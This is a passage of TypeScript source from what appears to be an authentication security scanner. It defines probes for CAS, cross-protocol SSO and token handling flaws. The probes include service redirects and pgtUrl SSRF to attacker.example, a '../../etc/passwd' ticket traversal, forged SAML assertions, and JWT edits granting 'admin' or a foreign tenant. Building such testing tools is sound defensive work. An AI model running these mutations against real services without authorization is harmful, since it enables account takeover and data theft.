    M('auth::cas', '5.2', 'long-lived ticket', casAny, (d) => setAnyParam(d, 'renew', null)),
    M('auth::cas', '5.3', 'login CSRF', casAny, foreignSession),
    M('auth::cas', '5.4', 'service path traversal', hasParam('service'), (d) =>
        setRedirectLike(d, 'service', (v) =>
            v
                ? v.replace(/\/?$/, '') + '/..//attacker.example/'
                : 'https://app.test/callback/..//attacker.example/'
        )
    ),
    M('auth::cas', '5.5', 'service origin change', hasParam('service'), (d) =>
        setRedirectLike(d, 'service', (v) => {
            if (!v) return `${ATTACKER}/callback`
            try {
                const u = new URL(v)
                u.host = 'attacker.example'
                return u.toString()
            } catch {
                return v
            }
        })
    ),
    M(
        'auth::cas',
        '5.6',
        'pgtUrl SSRF',
        (d) => hasParam('pgtUrl')(d) || casAny(d),
        (d) => setAnyParam(d, 'pgtUrl', `${ATTACKER}/pgt`)
    ),
    M(
        'auth::cas',
        '5.7',
        'ticket path traversal',
        (d) => hasParam('ticket')(d) && casAny(d),
        (d) => setAnyParam(d, 'ticket', '../../etc/passwd')
    ),
    M('auth::cas', '5.8', 'renew ignored', casAny, (d) => setAnyParam(d, 'renew', 'true')),
    M('auth::cas', '5.9', 'gateway leaks auth', casAny, (d) => setAnyParam(d, 'gateway', 'true')),
    M('auth::cas', '5.10', 'ticket validation without TLS', casAny, (d) => ({
        ...d,
        url: d.url.replace(/^https:/i, 'http:')
    })),

    // Module 6 — auth::chain. 6.8 logout replay resends the logout request unchanged.
    M('auth::chain', '6.1', 'aud not validated across services', hasJwt, (d) =>
        editJwt(d, {}, { aud: 'other-service' })
    ),
    M(
        'auth::chain',
        '6.2',
        'ID token used as access token',
        (d) => hasParam('id_token')(d) || (hasJwt(d) && oauthAny(d)),
        (d) => {
            const tok = getAnyParam(d, 'id_token')
            return tok
                ? setHeader(setAnyParam(d, 'id_token', null), 'Authorization', `Bearer ${tok}`)
                : d
        }
    ),
    M(
        'auth::chain',
        '6.3',
        'SAML assertion as OIDC token',
        (d) => samlAny(d) || hasJwt(d) || oauthAny(d),
        (d) =>
            bodyHas(d, /Assertion/)
                ? d
                : {
                      ...d,
                      body:
                          '<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol">' +
                          '<saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">' +
                          '<saml:Issuer>https://idp.test</saml:Issuer>' +
                          '<saml:Subject><saml:NameID>attacker@corp.com</saml:NameID></saml:Subject>' +
                          '</saml:Assertion></samlp:Response>'
                  }
    ),
    M(
        'auth::chain',
        '6.4',
        'AuthnRequest to OIDC endpoint',
        (d) => isAuthorize(d) || samlAny(d),
        (d) =>
            bodyHas(d, /AuthnRequest/)
                ? d
                : {
                      ...d,
                      body:
                          `<samlp:AuthnRequest xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" ` +
                          `ID="_attacker" Destination="${ATTACKER}/idp">` +
                          '<saml:Issuer xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">https://app.test/sp</saml:Issuer>' +
                          '</samlp:AuthnRequest>'
                  }
    ),
    M('auth::chain', '6.5', 'cross-tenant token acceptance', hasJwt, (d) =>
        editJwt(d, {}, { iss: 'https://attacker-tenant.example', tid: 'other-tenant' })
    ),
    M(
        'auth::chain',
        '6.6',
        'role escalation via act/may_act',
        (d) => hasJwt(d) || anyHas(d, /token-exchange|subject_token=/i),
        (d) =>
            hasJwt(d)
                ? editJwt(d, {}, { act: { sub: 'admin' }, may_act: { sub: 'admin' } })
                : setAnyParam(d, 'act', '{"sub":"admin"}', 'body')
    ),
    M('auth::chain', '6.7', 'subject confusion across protocols', hasJwt, (d) =>
        editJwt(d, {}, { sub: 'admin' })
    ),
    M('auth::chain', '6.8', 'logout not propagated', (d) => anyHas(d, /logout/i)),
    M(
        'auth::chain',
        '6.9',
        'insecure SSO cookies',
        (d) => header(d, 'Cookie') || hasJwt(d) || samlAny(d) || oauthAny(d),
        (d) => setHeader(d, 'Cookie', 'session=tapline-probe')
    ),
    M(
        'auth::chain',
        '6.10',
        'token exchange type confusion',
        (d) => hasParam('subject_token')(d) || anyHas(d, /token-exchange/i),
        (d) =>
            setAnyParam(d, 'subject_token_type', 'urn:ietf:params:oauth:token-type:saml2', 'body')
    ),

    // Module 7 — auth::common. 7.1 (timing) and 7.7 (response caching) are
    // observation probes: the draft is sent unchanged and the reply is compared.
    M('auth::common', '7.1', 'non-constant-time signature compare', () => true),
    M(
        'auth::common',
        '7.2',
        'case-insensitive token validation',
        () => true,
        (d) => ({
            ...d,
            headers: d.headers.replace(
                /^(Authorization:\s*)Bearer\b/im,
                (_m, p: string) => `${p}bearer`
            )
        })
    ),
    M(
        'auth::common',
        '7.3',
        'duplicate Authorization headers',
        () => true,
        (d) => {
            const lines = d.headers ? d.headers.split('\n') : []
            if (!lines.some((l) => /^Authorization:/i.test(l)))
                lines.push('Authorization: Bearer tapline-probe')
            lines.push('Authorization: Bearer invalid-token-probe')
            return { ...d, headers: lines.join('\n') }
        }
    ),
    M(
        'auth::common',
        '7.4',
        'token accepted in multiple transports',
        () => true,
        (d) => {
            const tok = bearerToken(d)
            if (!tok) return d
            const withQuery = urlParam(d, 'access_token', tok)
            return header(withQuery, 'Cookie')
                ? {
                      ...withQuery,
                      headers: withQuery.headers.replace(
                          /^Cookie:.*$/im,
                          (l) => `${l}; access_token=${tok}`
                      )
                  }
                : setHeader(withQuery, 'Cookie', `access_token=${tok}`)
        }
    ),
    M(
        'auth::common',
        '7.5',
        'token existence enumeration',
        () => true,
        (d) =>
            header(d, 'Authorization')
                ? {
                      ...d,
                      headers: d.headers.replace(
                          /^Authorization:.*$/im,
                          () => 'Authorization: Bearer nonexistent-token'
                      )
                  }
                : d
    ),
    M(
        'auth::common',
        '7.6',
        'CORS * with credentials',
        () => true,
        (d) => setHeader(d, 'Origin', ATTACKER)
    ),
    M('auth::common', '7.7', 'cached token responses', () => true),
    M(
        'auth::common',
        '7.8',
        'tokens in logs/Referer',
        () => true,
        (d) => {
            const tok = bearerToken(d)
            return tok ? setHeader(d, 'Referer', `https://app.test/?access_token=${tok}`) : d
        }
    )
]

export function applicableTests(draft: ComposeDraft, enabled?: readonly string[]): AuthTest[] {
    const on = enabled ? new Set(enabled) : undefined
    return authTests.filter((t) => t.applies(draft) && (!on || on.has(t.id)))
}
export function applicableByModule(
    draft: ComposeDraft,
    enabled?: readonly string[]
): Record<string, AuthTest[]> {
    const out: Record<string, AuthTest[]> = {}
    for (const t of applicableTests(draft, enabled)) {
        ;(out[t.module] ??= []).push(t)
    }
    return out
}
